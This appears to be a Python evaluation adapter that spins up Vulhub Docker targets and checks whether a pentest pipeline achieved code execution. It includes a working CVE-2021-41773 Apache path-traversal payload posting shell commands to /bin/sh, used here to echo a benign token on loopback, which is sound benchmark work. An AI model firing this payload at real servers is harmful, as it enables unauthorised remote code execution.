"""Vulhub RCE adapter(s) — the context-CVE→RCE impact lane.

Each Vulhub CVE is its own single-container env (a vendored docker-compose dir under
eval/targets/vulhub/<CVE>/). `make_adapter` turns one into a BenchmarkAdapter; the
solved-map comes from oracle_vulhub.marker_solved, gated on the pipeline confirming
the CVE AND an out-of-band benign re-exploit echoing a unique token (proof of code
execution). Unauthenticated RCE env → `seed_auth` is a no-op.

Status (2026-11-29): the oracle + this factory are unit-tested; the concrete
CVE-2021-41773 env's docker-compose is vendored, but its vulnerable `httpd.conf`
must be fetched from vulhub (egress-gated — see eval/targets/vulhub/README.md) before
`up()` yields a vulnerable target. `up()` fails loud if the env files are missing, so
the adapter can never silently measure a non-vulnerable target.
"""
from __future__ import annotations

import json
import subprocess
import time
import urllib.request
from pathlib import Path
from urllib.parse import urlsplit

from amaterasu.eval import oracle_vulhub, run_eval as _re
from amaterasu.eval.adapters.base import BenchmarkAdapter

_EVAL = Path(__file__).resolve().parents[1]
_REPO = Path(__file__).resolve().parents[2]
_WORKDIR = _REPO / "targets" / "localhost"


def _raw(url: str, *, method="GET", headers=None, body=None, timeout=8):
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except Exception as e:
        return getattr(e, "code", "ERR"), str(e)[:200]


def apache_cve_2021_41773_marker(base: str, token: str, http=_raw) -> str | None:
    """Benign out-of-band RCE: the mod_cgi path-traversal (CVE-2021-41773) runs
    `echo <token>`; the token in the response proves code execution. Read-only/benign
    (no writes/destruction), loopback only. Returns the token iff it executed."""
    path = "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
    body = f"echo Content-Type: text/plain; echo; echo {token}".encode()
    s, b = http(f"{base}{path}", method="POST", body=body)
    return token if isinstance(b, str) and token in b else None


def _read_state(workdir: Path) -> dict:
    p = Path(workdir) / "localhost" / "state.json"
    try:
        return json.loads(p.read_text())
    except Exception:
        return {}


def make_adapter(*, cve_id: str, compose_dir: Path, health_path: str,
                 marker_fn, token_seed: str = "amaRCE") -> BenchmarkAdapter:
    """Build a Vulhub RCE adapter. `marker_fn(base, token, http)->str|None` runs the
    benign re-exploit; `health_path` is a GET that 200s once the env is up."""
    compose = Path(compose_dir) / "docker-compose.yml"
    slug = "vulhub-" + cve_id.lower()

    def _env(base):
        import os
        env = dict(os.environ)
        env["VULHUB_PORT"] = str(urlsplit(base).port or 8080)
        return env

    def _require_env():
        if not compose.exists():
            raise RuntimeError(
                f"{cve_id} env not vendored at {compose} — fetch the vulhub env first "
                f"(see eval/targets/vulhub/README.md). Refusing to measure a missing target.")

    def _up(base):
        _require_env()
        subprocess.run(["docker", "compose", "-f", str(compose), "up", "-d"],
                       check=True, env=_env(base))

    def _wait(base):
        for _ in range(60):
            s, _b = _raw(f"{base}{health_path}")
            if s and s != "ERR":
                return
            time.sleep(2)
        raise RuntimeError(f"{cve_id} env did not become healthy")

    def _reset(base, *, reap, fetch_solved):
        def _soft():
            _re._reset_agent_workdir(_WORKDIR)   # oracle is pipeline-state-based
            subprocess.run(["docker", "compose", "-f", str(compose), "restart"],
                           check=True, env=_env(base))
        def _hard():
            subprocess.run(["docker", "compose", "-f", str(compose), "down", "-v"],
                           check=True, env=_env(base))
            _up(base); _wait(base); _re._reset_agent_workdir(_WORKDIR)
        _re._reset_until_zero(reap=reap, soft=_soft, hard=_hard,
                              wait=lambda: _wait(base), fetch_solved=fetch_solved)

    def _seed(workdir, base):
        return []                                # unauthenticated RCE env

    def _make_fetch(base, workdir):
        token = f"{token_seed}{abs(hash((cve_id, base))) % 10**8}"
        marker_read = lambda: marker_fn(base, token, _raw)
        return lambda: oracle_vulhub.marker_solved(
            _read_state(workdir), cve_id=cve_id, marker_read=marker_read, token=token)

    return BenchmarkAdapter(
        name=slug,
        spec_path=_EVAL / "specs" / "vulhub",
        scope_file=_EVAL / "scope" / slug,
        source_clone=_EVAL / "targets" / "vulhub" / cve_id / "_nosrc",
        default_base="http://localhost:8080",
        up=_up, wait_healthy=_wait, reset=_reset, seed_auth=_seed,
        make_fetch_challenges=_make_fetch,
        samples_during_run=False,
    )


# First registered env: Apache 2.4.49 path-traversal → mod_cgi RCE.
CVE_2021_41773 = make_adapter(
    cve_id="CVE-2021-41773",
    compose_dir=_EVAL / "targets" / "vulhub" / "CVE-2021-41773",
    health_path="/",
    marker_fn=apache_cve_2021_41773_marker,
)
